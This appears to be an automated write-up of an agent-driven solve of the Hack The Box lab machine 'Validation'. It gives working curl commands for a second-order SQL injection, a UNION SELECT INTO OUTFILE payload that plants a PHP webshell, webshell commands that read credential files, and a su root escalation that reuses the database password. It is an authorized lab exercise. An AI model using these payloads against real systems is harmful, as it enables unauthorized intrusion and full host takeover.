# Validation (HTB machine 382)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T13:02:28Z, IP `10.129.95.235`
- **ArTeX task** 37
- **User flag** `dcfa10abf889c545f5b28f14a26e9c58` — accepted
- **Root flag** `4b9b9688a62bd14f70dfea91b6c58f8c` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.95.235`.
- ArTeX task `37`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE (finding #71, `sql_injection`)
  - **high** — Application database password reused as system root password (su root -> uid 0) (finding #72, `weak_credentials`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.95.235 — port 80 (Apache 2.4.48, PHP 7.4.23), port 22 (SSH), port 8080 (nginx reverse proxy; irrelevant to this finding). (finding #71)
- Interface/parameter: POST / form field country (stored), rendered/queried by GET /account.php; also username is the same form but not required for the injection. (finding #71)
- Sink: /var/www/html/account.php line 33 (players query built from the stored country value). (finding #71)
- Backend: MariaDB 10.5.11 at 127.0.0.1, database registration, table registration(username, userhash, country, regtime), OS user mysql. (finding #71)
- Resulting artifact: /var/www/html/shell.php (webshell, world-executable by Apache). (finding #71)
- Related but distinct finding: #503 (application DB password reused as OS root password) — referenced, not duplicated here. (finding #71)
- Host 10.129.95.235 (HTB "Validation", Linux), ports 22/80/8080. (finding #72)
- File: /var/www/html/config.php (mode readable by the web user) — source of the secret. (finding #72)
- Interfaces: local su (PAM unix), MySQL uhc@localhost, and any code-execution context reachable by www-data (the /shell.php webshell written via the SQLi INTO OUTFILE). (finding #72)
- Accounts: OS root (password identical to app DB password), MySQL uhc@localhost (plaintext credential + full privileges). (finding #72)
- Related finding on this task: the SQL injection that yields the www-data foothold is reported separately (finding node 502, sql_injection); this report covers only the credential reuse / root escalation. (finding #72)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #71 (critical, `sql_injection`) — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE**
- **Enumeration / affected scope:** (1) Asset: 10.129.95.235 — port 80 (Apache 2.4.48, PHP 7.4.23), port 22 (SSH), port 8080 (nginx reverse proxy; irrelevant to this finding). (2) Interface/parameter: POST / form field country (stored), rendered/queried by GET /account.php; also username is the same form but not required for the injection. (3) Sink: /var/www/html/account.php line 33 (players query built from the stored country value). (4) Backend: MariaDB 10.5.11 at 127.0.0.1, database registration, table registration(username, userhash, country, regtime), OS user mysql. (5) Resulting artifact: /var/www/html/shell.php (webshell, world-executable by Apache). (6) Related but distinct finding: #503 (application DB password reused as OS root password) — referenced, not duplicated here.
- **Attack path:** An unauthenticated second-order SQL injection in the country field of the registration form at POST http://10.129.95.235/ ("UHC – September Qualifiers" app). The value is stored in registration.registration and later concatenated into a SELECT by /account.php (sink at line 33), so a registration alone yields attacker-controlled SQL as MySQL user uhc (GRANT ALL PRIVILEGES ON *.* + FILE). INTO OUTFILE then plants <?php system($_GET['x']); ?> in the web root and achieves remote code execution as www-data.
- **Key reproduction steps:** (1) Register with a benign baseline and confirm the profile renders the stored country: curl -s --noproxy '*' -i -X POST http://10.129.95.235/ -d 'username=testu&country=Brazil' → 302 Found, Set-Cookie: <redacted>, Location: /account.php. (2) Fetch the profile (cookie is md5("testu") = <hex omitted>): curl -s --noproxy '*' -b 'user=<hex omitted>' http://10.129.95.235/account.php → Other Players In Brazil and <li class='text-white'>testu</li>. (3) Prove the injection (one column): curl -s --noproxy '*' -X POST http://10.129.95.235/ --data-urlencode 'username=u2' --data-urlencode "country=Brazil' UNION SELECT 'pwned'-- -" then curl -s --noproxy '*' -b 'user=<Set-Cookie value>' http://10.129.95.235/account.php | grep pwned → <li class='text-white'>pwned</li>. (4) Write the webshell via the same stored field: curl -s --noproxy '*' -X POST http://10.129.95.235/ --data-urlencode 'username=u4' --data-urlencode "country=Brazil' UNION SELECT \"<?php system(\$_GET['x']); ?>\" INTO OUTFILE \"/var/www/html/shell.php\"-- -" then curl -s --noproxy '*' 'http://10.129.95.235/shell.php?x=id' → uid=33(www-data) gid=33(www-data) groups=33(www-data). (5) Enumerate as www-data: curl -s --noproxy '*' 'http://10.129.95.235/shell.php?x=cat%20/var/www/html/config.php' (DB creds), ...x=cat%20/home/htb/user.txt (user flag). Root via the reused password is finding #503.
- **Outcome / measured impact:** Executed live against the target on 2026-11-26 (all figures from command output, no estimation): Column count: 1 of 1 UNION probes succeeded — a one-column UNION SELECT 'pwned' added exactly one injected <li> (pwned) to a list that already held 6 stored rows. Multi-column variants were not needed. Negative control: 6 of 6 Cookie: <redacted>... payload variants (', '', ' OR 1=1-- -, UNION SELECT 1, 1,2, 1,2,3) returned byte-identical 646-byte pages, proving the cookie is not the injectable path and the vector is the stored country value. Second-order confirmation: a UNION SELECT username FROM users payload raised Uncaught Error: Call to a member function fetch_assoc() on bool in /var/www/html/account.php:33, i.e. the stored string was concatenated into the players query executed on the profile page. File write: 1 of 1 INTO OUTFILE attempts succeeded — /var/www/html/shell.php, 69 bytes, owner mysql:mysql, appeared in the directory listing (timestamp Nov 26 13:04). Code execution: shell.php?x=id returned uid=33(www-data) gid=33(www-data) groups=33(www-data); the shell executed every requested command. Data reach: /etc/passwd (25 accounts incl. www-data uid 33 and mysql uid 104), full /var/www/html listing, /home/htb/user.txt (flag <hex omitted>), and via su root /root/root.txt (<hex omitted>). DB privilege: SHOW GRANTS returned GRANT ALL PRIVILEGES ON *.* TO \uhc\@\localhost\; 4 databases reachable (information_schema, mysql, performance_schema, registration); secure_file_priv is empty, so INTO OUTFILE and LOAD_FILE work (the latter read /etc/passwd; /root/root.txt returned NULL because the mysql user cannot traverse /root). Definition of impact per the traffic record: the finding has no bound HTTP traffic (auto-binding was off, get_finding_traffic returned version: 0, bindings: []); every quote below is taken from the work#8 tool outputs (step ids cited in Evidence), not from a re-probe.

**Finding #72 (high, `weak_credentials`) — Application database password reused as system root password (su root -> uid 0)**
- **Enumeration / affected scope:** (1) Host 10.129.95.235 (HTB "Validation", Linux), ports 22/80/8080. (2) File: /var/www/html/config.php (mode readable by the web user) — source of the secret. (3) Interfaces: local su (PAM unix), MySQL uhc@localhost, and any code-execution context reachable by www-data (the /shell.php webshell written via the SQLi INTO OUTFILE). (4) Accounts: OS root (password identical to app DB password), MySQL uhc@localhost (plaintext credential + full privileges). (5) Related finding on this task: the SQL injection that yields the www-data foothold is reported separately (finding node 502, sql_injection); this report covers only the credential reuse / root escalation.
- **Attack path:** The MySQL application account uhc uses the plaintext password <password omitted>, stored in world-readable form in /var/www/html/config.php. That exact string is also the operating-system password of the root account on the host (10.129.95.235, HTB "Validation"), so any process running as the web user www-data — e.g. the PHP webshell obtained through the second-order SQL injection — can run su root and become uid=0(root).
- **Key reproduction steps:** (1) Obtain any command execution as www-data. In this engagement that was the webshell dropped through the second-order SQLi in the country field of the registration form: POST / with country=Brazil' UNION SELECT "<?php system($_GET['x']); ?>" INTO OUTFILE "/var/www/html/shell.php"-- -, then GET /shell.php?x=<cmd>. Verify the context: GET /shell.php?x=id → uid=33(www-data) gid=33(www-data) groups=33(www-data). (2) Read the application configuration to recover the credential: GET /shell.php?x=cat%20/var/www/html/config.php → $username = "uhc"; $password = <redacted>; (3) Reuse it against the local root account (no TTY/pty needed on this host): GET /shell.php?x=printf '<password omitted>\n' | su root -c "id; cat /root/root.txt" → Password: <redacted>) gid=0(root) groups=0(root) followed by <hex omitted>. (4) (Optional corroboration) confirm the same secret is the DB credential and carries full privileges: mysql -u uhc -p<password omitted> -e "show grants;" → GRANT ALL PRIVILEGES ON *.* TO \uhc\@\localhost\.
- **Outcome / measured impact:** 1 of 1 su root attempts succeeded: printf '<password omitted>\n' | su root -c "id; cat /root/root.txt" returned uid=0(root) gid=0(root) groups=0(root) and the real root flag <hex omitted> (32-byte content read end to end, exit status EXIT=0). 2 of 2 remote SSH login attempts with the same password failed (FAIL htb ... Authentication failed, FAIL root ... Authentication failed), bounding the reuse to the local su path. 1 of 1 MySQL authentication with the same password succeeded locally and SHOW GRANTS returned GRANT ALL PRIVILEGES ON *.* TO \uhc\@\localhost\, showing the same secret also grants full DB control. The su htb attempt failed (su: user htb does not exist ..., EXIT=1), so the reuse exposes root specifically, not the /home/htb account (which exists only as a directory). Basis: executed live against the target through the deployed webshell; command outputs quoted below. No HTTP request/response pair is bound to this finding (the exploitation was a local shell command issued through the webshell; capture binding was off for this record, version 0, bindings: []).

### Privilege escalation

- **Finding #71 (critical) — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE:** An unauthenticated second-order SQL injection in the country field of the registration form at POST http://10.129.95.235/ ("UHC – September Qualifiers" app). The value is stored in registration.registration and later concatenated into a SELECT by /account.php (sink at line 33), so a registration alone yields attacker-controlled SQL as MySQL user uhc (GRANT ALL PRIVILEGES ON *.* + FILE). INTO OUTFILE then plants <?php system($_GET['x']); ?> in the web root and achieves remote code execution as www-data.
- **Finding #72 (high) — Application database password reused as system root password (su root -> uid 0):** The MySQL application account uhc uses the plaintext password <password omitted>, stored in world-readable form in /var/www/html/config.php. That exact string is also the operating-system password of the root account on the host (10.129.95.235, HTB "Validation"), so any process running as the web user www-data — e.g. the PHP webshell obtained through the second-order SQL injection — can run su root and become uid=0(root).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 382).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=37` has status `done`, completed `2026-11-26T13:12:10.324219+00:00`.
- Findings recorded for this task: 2 (finding IDs #71, #72).

### Source references

- Queue entry: `notes/queue.json` (id 382, slug `validation-382`, state `solved`, retired `true`).
- Task record: `data/tasks/37/` (5 files; task name `HTB Validation (10.129.95.235)`).
- Local ARTEX task DB findings: #71, #72.
- Captured transcripts: `data/transcripts/conv-72.jsonl`, `data/transcripts/conv-73.jsonl`, `data/transcripts/exp37-planner.jsonl`, `data/transcripts/exp37-worker-i498.jsonl`, `data/transcripts/exp37-worker-i504.jsonl`, `data/transcripts/exp37-worker-i506.jsonl`, `data/transcripts/exp37-worker-i508.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.95.235`.
- Historical ARTEX run log: `.work/logs/box-382.log` (main checkout).
